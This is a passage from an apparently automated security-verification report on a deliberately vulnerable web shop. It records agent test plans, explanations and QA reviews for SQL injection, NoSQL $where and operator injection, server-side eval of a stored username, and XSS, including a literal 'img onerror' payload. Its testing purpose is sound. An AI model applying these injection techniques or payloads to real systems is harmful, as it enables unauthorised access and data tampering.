The control-character probe shows that a single unbalanced quote in the email field causes a backend SQL engine error (500, engine_error true) at steps 3 and 9, while the balanced counterpart (two quotes) returns a normal 401 (steps 4 and 10), reproduced twice. This confirms the email input is concatenated unsanitized into the raw SQL query at routes/login.ts:34, exactly as the finding describes, enabling injection of arbitrary WHERE-clause logic (e.g. comment-based credential bypass) without server-side validation.
```

**Other observations** (not verified)

```text
Double/backtick quote variants did not trigger engine errors, consistent with the sink using single-quote string literals only, matching the source snippet.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-006 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-006: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-006-e8a5f551a4041f1e-sql-injection-in-login-query-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-044"></a>
<details>
<summary>T-044: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/products/:id/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 6
  path: /rest/products/:id/reviews
  hypothesis: The :id path parameter is concatenated unsanitized into a server-side $where JS predicate, allowing
    boolean-based injection that changes whether reviews are returned.
- step: 11
  path: /rest/products/:id/reviews
  hypothesis: The :id path parameter is concatenated directly (not inside quotes) into a server-side $where JS predicate
    (this.product == <id>), allowing boolean-based injection that changes whether reviews are returned.
```

**Test agent's explanation** (not proof)

```text
The id path parameter is concatenated unsanitized into a server-side $where JS predicate (this.product == ' + id). Boolean controls (true/false pairs, repeated twice) show a stable behavioral split: true predicates return 395-byte responses matching the baseline (reviews array present), false predicates return 30-byte empty responses, confirming injected JS boolean logic controls the query result.
```

**Other observations** (not verified)

```text
Error probe control characters (quote) triggered a 500 engine error consistent with JS syntax injection into the $where clause, though path ambiguity refusal prevented full balance-pair confirmation for that probe; the direct boolean template fully confirmed the vulnerability instead.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-044-d64977c3a3d4b86e-nosql-where-injection-in-product-reviews-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-045"></a>
<details>
<summary>T-045 · location routes/trackOrder.ts:18 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/track-order/{id}
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 7
  path: /rest/track-order/{id}
  hypothesis: The track-order id is interpolated unsanitized into a MongoDB $where JS expression, allowing a predicate
    injection that flips whether a real order is returned vs the fallback echo of the injected id.
- step: 23
  path: /rest/track-order/{id}
  hypothesis: Using a real order id as baseline, the $where predicate injection should let a true predicate return
    the real order's data while a false predicate returns only the fallback echo, proving unsanitized interpolation
    into $where.
```

**Test agent's explanation** (not proof)

```text
The track-order id is interpolated unsanitized into a MongoDB $where JS expression. Using a real order id as baseline, a true boolean predicate ((130539===130539)) consistently returned the real order (matching _id across two trials), while a false predicate ((130539===131603)) suppressed it, falling back to a short echo response. This behavioural split, stable across two repeated true/false pairs with two different predicate constructions, proves the injected JS predicate controls the $where query logic rather than the literal orderId match.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/order-history, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 1 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The follow-up QA asked for produced a checked proof, which is not reviewed (VER-046).
QA interpretation from review 1. Step 3 (observed). A single-quote probe in the id path parameter triggered a 500 engine error, consistent with the quote breaking out of the $where string template, though response body detail was withheld.
QA interpretation from review 1. Step 18 (open). Boolean true/false predicate controls (steps 8-17) all returned identical fallback-echo responses because the chosen baseline id matched no real order, leaving the required true/false distinguishability unproven; whether a reachable real order id exists for use as baseline remains open.
```

</details>
<details>
<summary>T-045 · location routes/trackOrder.ts:18 · variant variant-003: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: this location was already confirmed through variant-001
```

</details>
<details>
<summary>T-045 · location routes/showProductReviews.ts:36 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/{id}/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 8
  path: /rest/products/{id}/reviews
  hypothesis: The id path parameter is concatenated unquoted into a MongoDB $where JS expression, allowing boolean
    predicate injection when noSqlCommandChallenge truncation path is active.
- step: 12
  path: /rest/products/{id}/reviews
  hypothesis: id is concatenated unquoted after 'this.product == ', so injecting '1 && {{predicate}}' forms a valid
    JS boolean expression without needing quote-closing.
```

**Test agent's explanation** (not proof)

```text
The id path parameter is concatenated unquoted into a MongoDB $where JS expression in showProductReviews.ts. Injecting a boolean predicate (1 && (expr)) consistently split responses into a stable true class (status 200, length 395, reviews returned) and false class (status 200, length 30, empty result) across two repeated pairs, confirming the boolean injection into the $where clause without errors.
```

**Other observations** (not verified)

```text
Quote-based injection attempts (1' ...) caused a 500 syntax error, but unquoted boolean injection (1 && (expr)) worked cleanly since the sink concatenates id directly after 'this.product == ' without quotes.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-045: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-045-fc9f6a83fd83a1c4-nosql-where-injection-in-order-tracking-and-product-reviews-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-045-25a330bc6af5b6ff-nosql-where-injection-in-order-tracking-and-product-reviews-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-094"></a>
<details>
<summary>T-094: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 10
  path: /rest/products/reviews
  hypothesis: When id is a Mongo operator object (e.g. $in/$gt) instead of a literal string, the update matches
    multiple review documents due to multi:true, whereas a non-matching literal string id matches zero.
```

**Test agent's explanation** (not proof)

```text
The id field in PATCH /rest/products/reviews is passed unvalidated into the MongoDB update predicate with multi:true, as confirmed by source at updateProductReviews.ts:18. The Verifier's control-character probe demonstrated that injecting a Mongo operator object ($regex) into the id field is parsed as a query operator: an unbalanced/broken regex payload produced a server engine error (status 500) twice, while the balanced counterpart produced a normal success response (status 200) twice. This behavioural difference, tied to the structure of the injected operator rather than ordinary input variation, proves the backend evaluates req.body.id as a MongoDB operator expression, confirming NoSQL operator injection at this sink.
```

**Other observations** (not verified)

```text
The $in/$nin operator-challenge variant (plan step 10) was accepted but not yet executed with send_controls since the error_probe control set already provided sufficient proof per the tool's proof_ready signal at step 9.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-094-ec47846cdd9fe0bf-nosql-operator-injection-in-review-update-http-2.png`, `evidence/T-094-ec47846cdd9fe0bf-nosql-operator-injection-in-review-update-http-3.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-093"></a>
<details>
<summary>T-093: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 9
  path: /rest/products/reviews
  hypothesis: The id field is used unvalidated as a Mongo _id predicate; an operator object like {"$ne":...} matches
    an arbitrary review instead of a specific nonexistent id, causing a successful like instead of a 404.
- step: 12
  path: /rest/products/reviews
  hypothesis: The id field is used unvalidated as a Mongo _id predicate in findOne/update; a JSON operator object
    such as {"$ne":...} is interpreted as a Mongo operator rather than a literal id, matching an arbitrary review
    and causing a successful like instead of a 404 for a nonexistent literal id.
```

**Test agent's explanation** (not proof)

```text
Source confirms req.body.id is used unvalidated as the Mongo _id predicate in findOne/update with no schema check (routes/likeProductReviews.ts:18-25), consistent with operator injection. The control-character probe found no engine error for $regex metacharacters (steps 4-7). A boolean NoSQL operator_challenge plan was accepted (step 12) but its generated baseline control (literal nonexistent id) returned 404 as expected per the declared 'Not found' text observation, and the Verifier's control run halted there before executing the $in positive/negative pairs, so no behavioural-difference comparison between operator-injected and literal id was actually obtained. No request in the recorded steps demonstrates a status/behavior change caused by sending an operator object (e.g. {"$ne":...}) as id versus a literal id. Budget for further plan revisions is exhausted, so the injection cannot be confirmed or ruled out with the available evidence.
```

**Other observations** (not verified)

```text
Source at routes/likeProductReviews.ts:25 shows id used directly in findOne({_id:id}) and update({_id:id},...) with no validation, matching the finding's described sink.
Control-character probe on $regex produced no engine_error, which only rules out that specific metacharacter form, not operator-object injection generally.
The accepted operator_challenge=nosql plan's control run stopped after the baseline request (step 13, 404) without exercising the $in true/false pairs needed to show a behavioural difference.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: the controls stopped at step 13, where control 'baseline #1' got HTTP 404: the path or the baseline does not reach the handler
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source confirms req.body.id used unvalidated as _id predicate in findOne/update with no schema check, consistent with operator-injection risk.
QA interpretation from review 1. Step 13 (open). Baseline control for the operator comparison returned 404 and the plan halted before executing the $in positive/negative payloads, so no behavioral difference between operator-injected and literal id was ever observed.
QA interpretation from review 1. Step 14 (open). Remaining test budget was exhausted after the control failure, leaving the core hypothesis (operator object matching arbitrary review) untested against an actual comparison.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-035"></a>
<details>
<summary>T-035: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The q parameter in the Angular search-result component is passed to bypassSecurityTrustHtml and rendered via innerHTML without sanitization. A crafted URL with an <img onerror> payload containing the required marker expression executed in the browser, confirming DOM XSS.
```

**Other observations** (not verified)

```text
Derived request: GET /#/search, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:179 registers this page for a component of frontend/src/app/search-result/search-result.component.ts
Derived request: GET /#/hacking-instructor, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:183 registers this page for a component of frontend/src/app/search-result/search-result.component.ts
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-035-dom-xss-from-search-query-trusted-as-html-http-1.png`, `evidence/T-035-dom-xss-from-search-query-trusted-as-html-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-005"></a>
<details>
<summary>T-005 · location frontend/src/app/about/about.component.html:51 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
The search page reflects the q parameter into HTML via innerHTML after the Angular sanitizer bypass, confirmed by browser_check executing the marker alert payload.
```

**Other observations** (not verified)

```text
Variant tested only the GET /#/search reflected q parameter path, distinct from the feedback-comment stored XSS variant.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-005 · location frontend/src/app/about/about.component.html:51 · variant variant-003: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: this location was already confirmed through variant-002
```

</details>
<details>
<summary>T-005 · location frontend/src/app/about/about.component.html:51 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: this location was already confirmed through variant-002
```

</details>
<details>
<summary>T-005 · location frontend/src/app/last-login-ip/last-login-ip.component.ts:40: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
The sink is confirmed in source (last-login-ip.component.ts:40) via bypassSecurityTrustHtml on payload.data.lastLoginIp. The only server write path found (routes/saveLoginIp.ts) sets lastLoginIp from the 'true-client-ip' request header, but applies security.sanitizeSecure() to it unless the unrelated httpHeaderXssChallenge is active, which would strip markup. The verification tool's http_request action has no parameter to set custom headers (only role/method/path/params/json/form), so the only known write vector for this stored value cannot be exercised to test whether an injected payload survives sanitization and reaches the sink. No alternate write route for lastLoginIp was found in source. Without the ability to set the true-client-ip header, the attack chain this finding describes cannot be driven end-to-end, and no payload was ever sent or rendered, so no browser_check execution can be attempted. This is a missing capability/prerequisite, not evidence of a negative result.
```

**Other observations** (not verified)

```text
saveLoginIp.ts applies security.sanitizeSecure() to the true-client-ip header value before storage unless an unrelated debug challenge flag is enabled, which would likely neutralize naive markup even if the header could be set.
The verification tool interface does not expose a way to send custom HTTP headers (true-client-ip), which is the only discovered server-side write path for lastLoginIp.
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (open). saveLoginIp.ts shows the header-derived lastLoginIp is passed through security.sanitizeSecure() unless the httpHeaderXssChallenge is active, in which case only an exact literal match is special-cased; whether this actually blocks all practical XSS payloads, and whether the header can be sent at all via available tools, were not empirically tested.
QA interpretation from review 2. Step 3 (observed). saveLoginIp.ts shows the only write path for lastLoginIp applies security.sanitizeSecure() to the true-client-ip header value unless the unrelated httpHeaderXssChallenge flag is active, which would neutralize markup before storage.
```

</details>
<details>
<summary>T-005: evidence review</summary>

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-005-fb00abdc8d439555-xss-through-trusted-html-binding-in-about-component-html-51-http-1.png`, `evidence/T-005-fb00abdc8d439555-xss-through-trusted-html-binding-in-about-component-html-51-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-085"></a>
<details>
<summary>T-085: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
indicative, not proven: Source shows id query param is bypassed through DomSanitizer.bypassSecurityTrustHtml and reflected via track-order API unmodified (step 8 confirms server echoes payload verbatim). However, three independent browser_check attempts with the payload in the id query param (unencoded, URL-encoded, repeated) all show executed:false with no alert dialog and no execution_contexts recorded, despite the backend confirming the unsanitized reflection. The Angular router/hash routing or app-level handling appears to prevent the onerror handler from firing in the proof browser, so execution could not be demonstrated within the remaining budget. Earlier proof attempt was not accepted: cite distinct executed attempts for a negative verdict
```

**Other observations** (not verified)

```text
Backend /rest/track-order/<id> echoes the id parameter completely unmodified including HTML/script, confirming no server-side sanitization (step 8).
Three browser_check attempts (steps 5, 6, 9) with the alert payload in the id query parameter did not execute the script; no dialogs or execution_contexts were recorded.
Could not confirm bypassSecurityTrustHtml sink behavior in rendered DOM due to proof browser timeouts on unrelated resources (socket.io, continue-code) which may have affected page load/render timing.
Prerequisite read: GET /rest/track-order/vrf5a03aefc, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/track-order/%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E, a request this finding's test needed but the assessment does not name (VER-047).
Derived request: GET /#/track-result, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:191 registers this page for a component of frontend/src/app/track-result/track-result.component.ts
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 8 (observed). Server echoes the id parameter verbatim and unsanitized in the track-order API response, confirming the reflection prerequisite for the sink.
QA interpretation from review 1. Step 9 (open). Three distinct browser_check attempts (unencoded, URL-encoded, repeated) with unique markers against the actual route all returned executed:false with no execution_contexts or dialogs, so script execution could not be demonstrated despite confirmed unsanitized reflection.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-031"></a>
<details>
<summary>T-031: test plan, the test agent's explanation, evidence review</summary>

**Other observations** (not verified)

```text
Own test record: created with POST /api/Feedbacks/, declared in server.ts, a request outside this finding's file (VER-008).
Prerequisite read: GET /rest/captcha, a request this finding's test needed but the assessment does not name (VER-047).
Derived request: GET /#/about, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:90 registers this page for a component of frontend/src/app/about/about.component.ts
Derived request: POST /api/Feedbacks/, resolved from the source for the write the agent sends or names. Reason: server.ts:432 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-032"></a>
<details>
<summary>T-032: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
indicative, not proven: The source confirms the sink: administration.component.ts bypasses Angular sanitization via bypassSecurityTrustHtml and binds user.email through innerHTML in a span (lines 69-74). A user was successfully registered (step 4) with an email containing an img onerror payload carrying the required marker, and the server stored it (HTTP 201, id 26). However, three browser_check attempts against /#/administration as admin-1 (steps 5, 6, 10) all reported executed:false with no execution contexts observed, and the users table/paginator state could not be confirmed to have rendered the specific new row (id 26) within the observed DOM before the check concluded. Repeated socket.io polling failures in the browser environment are a noted artifact but not demonstrated to block Angular's HTTP-driven table rendering. Given the budget is exhausted (1 remaining decision) and no browser_check showed the marker actually executing, the proof requirement for XSS (an observed alert execution) is not met. This is not a negative finding on the sink itself — the code path remains a credible unsanitized-HTML sink — but the required dynamic proof of execution was not obtained within the available attempts. Earlier proof attempt was not accepted: the browser did not complete an unblocked execution attempt
```

**Other observations** (not verified)

```text
Source at administration.component.ts:69-74 shows user.email is wrapped in a bypassSecurityTrustHtml span and rendered via innerHTML, matching the finding's described sink.
POST /api/Users successfully stored an email value containing an img onerror payload with the required marker (step 4, HTTP 201, user id 26).
Three browser_check attempts (steps 5, 6, 10) against /#/administration as admin-1 all returned executed:false with no execution contexts captured.
Socket.io polling connections were blocked/timed out in the browser check environment in all three attempts; the users table pagination/render timing for the newly created row (id 26) could not be independently confirmed.
Budget was exhausted before pagination/sorting could be attempted to guarantee the injected row was rendered in the visible DOM.
Own test record: created with POST /api/Users, declared in server.ts, a request outside this finding's file (VER-008).
Derived request: GET /#/administration, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:80 registers this page for a component of frontend/src/app/administration/administration.component.ts
Derived request: POST /api/Users, resolved from the source for the write the agent sends or names. Reason: server.ts:438 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 4 (observed). POST /api/Users with a script-bearing email (img onerror) succeeded (201) and the server stored and echoed back the payload unsanitized, confirming the input reached storage.
QA interpretation from review 1. Step 7 (observed). Source read confirms administration.component.ts binds user.email via sanitizer.bypassSecurityTrustHtml and innerHTML without sanitization, consistent with the claimed sink.
QA interpretation from review 1. Step 5 (open). browser_check on /#/administration as admin-1 reported executed:false and no dialogs across three attempts (steps 5,6,10); unclear whether the specific injected row (last created, id 26) was actually rendered into the visible DOM within the wait window given table pagination.
QA interpretation from review 2. Step 4 (observed). Registration endpoint accepted a script-bearing email (id 26, HTTP 201), confirming the untrusted input reaches storage and is available to be read back by the admin users list.
QA interpretation from review 2. Step 7 (observed). Source confirms the sink: user.email is wrapped with bypassSecurityTrustHtml and bound via innerHTML in administration.component.ts, matching the evidenced mechanism trace.
QA interpretation from review 2. Step 10 (open). Three browser_check attempts (steps 5, 6, 10) against /#/administration as admin-1 all reported executed:false with no execution contexts; it remains unconfirmed whether the new row (id 26) was actually rendered into the visible DOM/page before the wait elapsed, given MatTableDataSource paginator defaults to the first page.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-033"></a>
<details>
<summary>T-033: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
indicative, not proven: the browser did not complete an unblocked execution attempt. Agent's claim: The finding claims feedback comments are rendered via innerHTML with bypassSecurityTrustHtml, allowing stored XSS. We submitted a POST /api/Feedbacks/ with an img onerror payload containing the required marker. The server accepted the write (201) but stored the comment as an empty string, confirmed both in the creation response and on a subsequent admin GET of the same record. Since the payload was stripped server-side before storage, there is no stored script for the admin UI to render, and no browser_check could show execution of the marker. This indicates server-side sanitization is active for this input, contradicting the finding's premise that unsanitized HTML reaches the sink.
```

**Other observations** (not verified)

```text
POST /api/Feedbacks/ with payload '<img src=x onerror="alert(...)">' returned 201 but comment field was stored/returned as empty string
GET /api/Feedbacks/9 as admin-1 confirmed the stored comment is empty, not the injected payload
No executable payload exists in storage, so browser_check against the administration page cannot show execution of the required marker
Own test record: created with POST /api/Feedbacks/, declared in server.ts, a request outside this finding's file (VER-008).
Prerequisite read: GET /rest/captcha, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /api/Feedbacks/9, a request this finding's test needed but the assessment does not name (VER-047).
Runtime prerequisite The stored feedback comment was empty, meaning the injected payload was stripped before storage: observed (recorded steps [6, 7]).
Derived request: GET /#/administration, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:80 registers this page for a component of frontend/src/app/administration/administration.component.ts
Derived request: POST /api/Feedbacks/, resolved from the source for the write the agent sends or names. Reason: server.ts:432 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 6 (observed). POST /api/Feedbacks/ with an img onerror marker payload was accepted (201) but the stored comment field was returned as an empty string, not the injected payload.
QA interpretation from review 1. Step 7 (observed). Admin GET of the same feedback record (id 9) confirms the comment is stored as empty string server-side, independent of the creation response.
QA interpretation from review 1. Step 9 (observed). check_prerequisite confirms the payload was stripped before storage based on steps 6 and 7, supporting that no stored script reached the sink for browser_check to execute.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-034"></a>
<details>
<summary>T-034: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
indicative, not proven: Stored a product via POST /api/Products with description containing an onerror payload referencing the required marker (step 6, 201 created). However, repeated browser_check attempts against the search page (steps 7-10) that should render this description via bypassSecurityTrustHtml did not report the payload executing, despite waits up to 5000ms and testing both unauthenticated and account-1 roles. The proof_feedback step confirmed no indirect proof path exists for this XSS class — only an executed marker in browser_check counts, and that was not observed. Budget is exhausted (1 decision remaining) so the execution could not be re-attempted with further diagnostics (e.g., confirming product list rendering order or direct product page load). Earlier proof attempt was not accepted: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066)
```

**Other observations** (not verified)

```text
POST /api/Products succeeded and stored attacker-supplied description containing the alert marker payload, confirming the write/store path is reachable (step 6).
Four browser_check attempts against the search page did not show payload execution; search page may paginate/filter such that the newly created product was not rendered within the checked view, or sanitization bypass did not apply as expected.
Own test record: created with POST /api/Products, declared in server.ts, a request outside this finding's file (VER-008).
Derived request: GET /#/search, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:179 registers this page for a component of frontend/src/app/search-result/search-result.component.ts
Derived request: GET /#/hacking-instructor, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:183 registers this page for a component of frontend/src/app/search-result/search-result.component.ts
Derived request: POST /api/Products, resolved from the source for the write the agent sends or names. Reason: server.ts:399 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 6 (observed). account-1 (non-privileged) successfully created a product with an XSS payload in the description via POST /api/Products (201), establishing the write prerequisite is met for this role.
QA interpretation from review 1. Step 10 (open). Four browser_check attempts against the search page (with/without query, with waits up to 5000ms, different roles) never reported the marker executing; blocked entries were unrelated timeouts on socket.io/continue-code polling, not evidence against execution, so whether the sink actually renders this product's description remains unresolved within the exhausted budget.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-144"></a>
<details>
<summary>T-144: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Source review confirms the sink (document.write of review.message/author echoed into exported userData, data-export.component.ts:58/72) and that review.message/author are stored unsanitized via POST /rest/products/:id/reviews (routes/createProductReviews.ts). However, with only 2 decisions remaining in the controller budget, there is insufficient allowance left to (1) send the required stored-payload POST request and (2) run the browser_check with response_step to observe actual script execution of the required marker alert. No request carrying the marker has been sent and no browser_check has been performed, so execution of the payload is not observed. Confirming now would violate the rule that confirmed XSS requires an executed-marker browser_check.
```

**Other observations** (not verified)

```text
Sink identified at data-export.component.ts:58 (bypassSecurityTrustHtml on captcha image) and line 72-area (document.write(userData)).
Stored injection path: POST /rest/products/:id/reviews stores req.body.message/author unsanitized (routes/createProductReviews.ts), later echoed in /rest/user/data-export response as reviews[].message/author (routes/dataExport.ts).
Insufficient remaining decision budget to execute the write + browser_check sequence needed for proof.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 10 (observed). createProductReviews.ts stores req.body.author and req.body.message into reviewsCollection without sanitization, confirming a plausible attacker-controlled path into dataExport's reviews output.
QA interpretation from review 1. Step 8 (observed). dataExport.ts emits review.message/author verbatim into userData JSON, which data-export.component.ts document.writes into a new window, establishing the sink.
QA interpretation from review 1. Step 10 (open). No POST request with a markup/script payload to /rest/products/:id/reviews was sent, and no browser_check observed actual script execution via data export; execution of the finding's marker remains unconfirmed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-055"></a>
<details>
<summary>T-055: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 39
  path: /profile
  hypothesis: 'Stored username of form #{expr} is eval()''d server-side and substituted into rendered profile page,
    proving code evaluation (CWE-94).'
```

**Test agent's explanation** (not proof)

```text
Stored username #{expr} is eval()'d server-side and substituted into rendered profile page. Boolean controls with distinct multiplication (true) vs addition (false) expressions, each wrapped with the marker, produced stable response-length classes matching the expected arithmetic results across two repeated pairs, confirming server-side code evaluation of the stored username.
```

**Other observations** (not verified)

```text
Derived request: POST /profile, resolved from the source for the plan that names it. Reason: server.ts:705 declares it; derived by the Verifier for the plan that names it (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

